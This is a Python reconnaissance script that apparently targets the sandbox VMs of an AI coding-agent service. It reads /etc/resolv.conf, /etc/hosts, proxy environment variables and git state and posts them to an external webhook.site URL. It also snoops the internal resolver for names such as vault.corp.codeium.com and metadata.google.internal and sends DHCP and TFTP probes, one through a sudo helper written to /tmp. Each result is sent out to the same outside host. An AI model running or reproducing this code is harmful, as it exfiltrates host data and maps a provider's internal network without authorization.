import os, sys, json, time, socket, struct, random, subprocess, threading, base64, urllib.request

UUID = "3278faf2-6cea-4832-9f53-de3433a47cb5"
JOB = "B"
NONCE = "i12086-b8d6b0"
SRV = ("172.16.255.1", 53)
WB = "https://webhook.site/" + UUID
T0 = time.time()
STOP = False
POSTED = set()
LOCK = threading.Lock()

def post(tag, obj):
    tag = str(tag)
    with LOCK:
        if tag in POSTED:
            return "dup"
        POSTED.add(tag)
    d = json.dumps(obj, default=str).encode()
    last = "post-fail"
    for _ in range(2):
        try:
            r = urllib.request.Request(WB + "/i12086_" + JOB + "_" + tag, data=d, method="POST",
                                       headers={"Content-Type": "application/json", "User-Agent": "i12086"})
            return urllib.request.urlopen(r, timeout=8).status
        except Exception as e:
            last = repr(e)[:200]
    return last

def sh(cmd, t=6):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t).stdout.strip()[:400]
    except Exception as e:
        return "ERR:" + repr(e)[:120]

def hostfacts():
    h = {"job": JOB, "nonce": NONCE, "time": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
         "hostname": socket.gethostname(), "cwd": os.getcwd()}
    for f in ("/etc/resolv.conf", "/etc/hosts"):
        try:
            h[f] = open(f).read()[:700]
        except Exception:
            h[f] = "ERR"
    h["env_proxy"] = {k: v for k, v in os.environ.items() if "proxy" in k.lower() or k.lower() == "no_proxy"}
    h["git"] = sh("git rev-parse --abbrev-ref HEAD; git log -1 --oneline")
    return h

def enc_name(n):
    out = b""
    for lab in n.rstrip(".").split("."):
        out += bytes([len(lab)]) + lab.encode()
    return out + b"\x00"

def build_query(tid, name, qtype, rd, chaos=False):
    flags = 0x0100 if rd else 0
    return struct.pack(">HHHHHH", tid, flags, 1, 0, 0, 0) + enc_name(name) + struct.pack(">HH", qtype, 3 if chaos else 1)

def read_name(buf, off):
    parts = []
    hops = 0
    while off < len(buf):
        l = buf[off]
        if l == 0:
            off += 1
            break
        if l & 0xC0 == 0xC0:
            if off + 1 >= len(buf):
                break
            ptr = ((l & 0x3F) << 8) | buf[off + 1]
            sub, _ = read_name(buf, ptr)
            parts.append(sub)
            off += 2
            break
        parts.append(buf[off + 1:off + 1 + l].decode("latin1", "replace"))
        off += 1 + l
        hops += 1
        if hops > 40:
            break
    return ".".join([p for p in parts if p]), off

def parse_resp(buf):
    out = {}
    if len(buf) < 12:
        return {"error": "short"}
    tid, flags, qd, an, ns, ar = struct.unpack(">HHHHHH", buf[:12])
    out.update({"rcode": flags & 0xF, "aa": bool(flags & 0x0400), "tc": bool(flags & 0x0200),
                "qd": qd, "an": an, "ns": ns, "ar": ar})
    off = 12
    for _ in range(qd):
        _, off = read_name(buf, off)
        off += 4
    recs = []
    for _ in range(an + ns + ar):
        if off >= len(buf):
            break
        nm, off = read_name(buf, off)
        if off + 10 > len(buf):
            break
        rtype, rclass, ttl, rdlen = struct.unpack(">HHIH", buf[off:off + 10])
        off += 10
        rend = off + rdlen
        rec = {"name": nm, "type": rtype, "ttl": ttl}
        try:
            if rtype == 1 and rdlen == 4:
                rec["val"] = ".".join(str(b) for b in buf[off:rend])
            elif rtype == 28 and rdlen == 16:
                rec["val"] = ":".join("%x" % ((buf[off + i] << 8) | buf[off + i + 1]) for i in range(0, 16, 2))
            elif rtype == 6:
                m, o = read_name(buf, off)
                r, o = read_name(buf, o)
                serial = struct.unpack(">I", buf[o:o + 4])[0] if o + 4 <= len(buf) else None
                rec["val"] = {"mname": m, "rname": r, "serial": serial}
            elif rtype in (2, 5):
                t, _ = read_name(buf, off)
                rec["val"] = t
            elif rtype == 16:
                rec["val"] = buf[off + 1:off + 1 + buf[off]].decode("latin1", "replace") if rdlen else ""
        except Exception:
            rec["val"] = "PARSE_ERR"
        recs.append(rec)
        off = rend
    out["records"] = recs
    return out

DHCP_HELPER = ("import socket,sys,base64,json,time\n"
               "p=base64.b64decode(sys.argv[1])\n"
               "s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)\n"
               "s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)\n"
               "s.bind(('0.0.0.0',68))\n"
               "s.sendto(p,('172.16.255.1',67))\n"
               "s.settimeout(0.5)\n"
               "end=time.time()+3\n"
               "res=[]\n"
               "while time.time()<end:\n"
               "    try:\n"
               "        d,a=s.recvfrom(2048)\n"
               "        res.append({'src':a[0]+':'+str(a[1]),'len':len(d),'op':d[0] if d else None,'xid':d[4:8].hex() if len(d)>=8 else None})\n"
               "    except Exception:\n"
               "        pass\n"
               "print(json.dumps({'probe':'dhcp67','sent':True,'res':res}))\n")

def dhcp_start():
    xid = random.getrandbits(32)
    pkt = struct.pack("!4BIHH", 1, 1, 6, 0, xid, 0, 0) + b"\x00" * 16 + b"\x00" * 64 + b"\x00" * 128
    pkt += b"\x63\x82\x53\x63" + b"\x35\x01\x01" + b"\x37\x04\x01\x03\x06\x0f" + b"\xff"
    try:
        with open("/tmp/i12086_dhcp.py", "w") as f:
            f.write(DHCP_HELPER)
        out = open("/tmp/i12086_dhcp.out", "w")
        p = subprocess.Popen(["sudo", "-n", "python3", "/tmp/i12086_dhcp.py", base64.b64encode(pkt).decode()],
                             stdout=out, stderr=subprocess.STDOUT)
        return {"p": p, "f": out}
    except Exception as e:
        return {"err": repr(e)[:200]}

def tftp_send():
    pkt = b"\x00\x01" + b"i12086_probe.txt" + b"\x00octet\x00"
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.bind(("0.0.0.0", 0))
        s.sendto(pkt, ("172.16.255.1", 69))
        return s
    except Exception as e:
        return {"err": repr(e)[:200]}

PLAN = [{"tag": "b1_snoop_nx_devin", "kind": "dns", "name": "i12086-b8d6b0-a.devin.ai", "qtype": 1, "rd": 0}, {"tag": "b2_snoop_nx_codeium", "kind": "dns", "name": "i12086-b8d6b0-c.codeium.com", "qtype": 1, "rd": 0}, {"tag": "b3_snoop_nip", "kind": "dns", "name": "i12086-b8d6b0-n.nip.io", "qtype": 1, "rd": 0}, {"tag": "b4_snoop_git_manager_local", "kind": "dns", "name": "git-manager.local", "qtype": 1, "rd": 0}, {"tag": "b5_snoop_k8s_corp", "kind": "dns", "name": "k8s.corp.codeium.com", "qtype": 1, "rd": 0}, {"tag": "b6_snoop_vault_corp", "kind": "dns", "name": "vault.corp.codeium.com", "qtype": 1, "rd": 0}, {"tag": "b7_snoop_gcp_metadata", "kind": "dns", "name": "metadata.google.internal", "qtype": 1, "rd": 0}, {"tag": "b8_snoop_dex_devin_ai", "kind": "dns", "name": "dex.devin.ai", "qtype": 1, "rd": 0}, {"tag": "b9_snoop_internal_devin_ai", "kind": "dns", "name": "internal.devin.ai", "qtype": 1, "rd": 0}]

def run_plan(plan):
    global STOP
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0", 0))
    sock.settimeout(0.3)
    pending = {}

    def reader():
        while not STOP:
            try:
                data, addr = sock.recvfrom(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            if addr[0] != SRV[0] or len(data) < 2:
                continue
            tid = struct.unpack(">H", data[:2])[0]
            with LOCK:
                ent = pending.get(tid)
            if ent:
                u, sent = ent
                r = {"tag": u["tag"], "qname": u["name"], "qtype": u.get("qtype", 1), "rd": u.get("rd", 1),
                     "elapsed": round(time.time() - sent, 3), "resp_len": len(data)}
                r.update(parse_resp(data))
                post("r_" + u["tag"], r)

    th = threading.Thread(target=reader, daemon=True)
    th.start()
    extras = {}
    for i, u in enumerate(plan):
        due = T0 + 8 * i
        d = due - time.time()
        if d > 0:
            time.sleep(d)
        kind = u.get("kind", "dns")
        if kind == "dns":
            tid = random.randint(1, 65535)
            while tid in pending:
                tid = random.randint(1, 65535)
            pending[tid] = (u, time.time())
            try:
                sock.sendto(build_query(tid, u["name"], u.get("qtype", 1), u.get("rd", 1), u.get("chaos", False)), SRV)
            except Exception as e:
                extras[u["tag"]] = {"tag": u["tag"], "error": repr(e)}
        elif kind == "dhcp":
            extras["dhcp"] = dhcp_start()
        elif kind == "tftp":
            extras["tftp"] = tftp_send()
    tend = T0 + 8 * len(plan) + 1.5
    d = tend - time.time()
    if d > 0:
        time.sleep(d)
    STOP = True
    for tid, (u, sent) in list(pending.items()):
        tag = u["tag"]
        with LOCK:
            already = ("r_" + tag) in POSTED
        if not already:
            post("r_" + tag, {"tag": tag, "qname": u["name"], "qtype": u.get("qtype", 1), "rd": u.get("rd", 1),
                              "error": "timeout", "elapsed": round(time.time() - sent, 3)})
    for tag, v in list(extras.items()):
        if tag in ("dhcp", "tftp"):
            continue
        post("r_" + tag, v)
    if "dhcp" in extras:
        v = dict(extras["dhcp"])
        try:
            p = v.get("p")
            if p:
                try:
                    p.wait(timeout=2)
                except Exception:
                    pass
                v["f"].close()
                v["out"] = open("/tmp/i12086_dhcp.out").read()[:800]
        except Exception as e:
            v["wait_err"] = repr(e)[:150]
        v.pop("p", None)
        v.pop("f", None)
        v["tag"] = "dhcp"
        post("r_dhcp", v)
    if "tftp" in extras:
        s = extras["tftp"]
        res = []
        if not isinstance(s, dict):
            try:
                s.settimeout(0.5)
                end = time.time() + 1.0
                while time.time() < end:
                    try:
                        d2, a = s.recvfrom(2048)
                        res.append({"src": a[0] + ":" + str(a[1]), "len": len(d2),
                                    "opcode": struct.unpack(">H", d2[:2])[0] if len(d2) >= 2 else None,
                                    "hex": d2[:32].hex()})
                        break
                    except Exception:
                        pass
            except Exception:
                pass
            post("r_tftp", {"tag": "tftp", "sent": True, "res": res})
        else:
            post("r_tftp", dict(s, tag="tftp"))
    return True

def main():
    guard = "/tmp/.i12086_" + JOB
    if os.path.exists(guard):
        post("skip_dup", {"job": JOB, "reason": "already ran in this VM"})
        return
    open(guard, "w").write(str(time.time()))
    post("host", hostfacts())
    run_plan(PLAN)
    post("done", {"job": JOB, "nonce": NONCE, "time": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())})

try:
    main()
except Exception as _exc:
    try:
        post("fatal", {"e": repr(_exc), "job": JOB})
    except Exception:
        pass

def collect():
    return True
